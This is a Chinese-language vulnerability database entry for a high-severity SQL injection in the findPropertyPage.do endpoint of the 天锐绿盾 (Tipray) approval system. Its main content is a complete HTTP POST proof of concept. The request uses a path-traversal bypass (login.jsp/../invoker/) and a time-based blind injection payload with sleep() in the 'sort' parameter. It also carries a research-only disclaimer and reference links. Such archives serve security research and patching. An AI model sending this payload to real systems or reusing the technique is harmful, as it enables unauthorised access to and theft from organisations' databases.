---
title: 天锐绿盾审批系统 findPropertyPage.do SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 天锐绿盾
product: 天锐绿盾审批系统
published: '2025-12-01'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1995327749656547328
biupoc_url: https://poc.biu.life/ti/GVSYwflwZqguSsd9Q4bEtaRt5qmE6-Q54O_gVyFWMQygb_PHMVMmamwnesCCI2MGdIyEo9Gx6NHbVrgV9XedD46FLnsESHh1IWKVQhAD1k2kOxJTbAJZ
references:
- https://mrxn.net/jswz/trwfe-invoker-findPropertyPage-sqli.html
- https://cn-sec.com/archives/4739048.html
- https://www.this-is-y.top/2025/09/02/%E5%A4%A9%E9%94%90%E7%BB%BF%E7%9B%BE%E5%AE%A1%E6%89%B9%E7%B3%BB%E7%BB%9F/
- https://cn-sec.com/archives/tag/%E5%A4%A9%E9%94%90%E7%BB%BF%E7%9B%BE
- https://mrxn.net/jswz/trwfe-findModulePage-sqli.html
---

# 天锐绿盾审批系统 findPropertyPage.do SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GVSYwflwZqguSsd9Q4bEtaRt5qmE6-Q54O_gVyFWMQygb_PHMVMmamwnesCCI2MGdIyEo9Gx6NHbVrgV9XedD46FLnsESHh1IWKVQhAD1k2kOxJTbAJZ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：天锐绿盾审批系统
- **收录日期**：2025-12-01
- **PoC 状态**：Public

## 描述

天锐绿盾审批系统 findPropertyPage.do SQL注入漏洞

## PoC

```http
POST /trwfe/login.jsp/../invoker/findPropertyPage.do HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate
Upgrade-Insecure-Requests: 1
Priority: u=0, i
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:145.0) Gecko/20100101 Firefox/145.0
Content-Type: application/x-www-form-urlencoded
Content-Length: 87

tenantId=1&categoryId=1&sort=1%20or+(select+1337+from+(select(sleep(5)))test)&order=asc
```

独立文件：[`pocs/2025/2025_天锐绿盾审批系统-findpropertypage-do-sql注入漏洞.http`](../../pocs/2025/2025_天锐绿盾审批系统-findpropertypage-do-sql注入漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1995327749656547328
- https://mrxn.net/jswz/trwfe-invoker-findPropertyPage-sqli.html
- https://cn-sec.com/archives/4739048.html
- https://www.this-is-y.top/2025/09/02/%E5%A4%A9%E9%94%90%E7%BB%BF%E7%9B%BE%E5%AE%A1%E6%89%B9%E7%B3%BB%E7%BB%9F/
- https://cn-sec.com/archives/tag/%E5%A4%A9%E9%94%90%E7%BB%BF%E7%9B%BE
- https://mrxn.net/jswz/trwfe-findModulePage-sqli.html
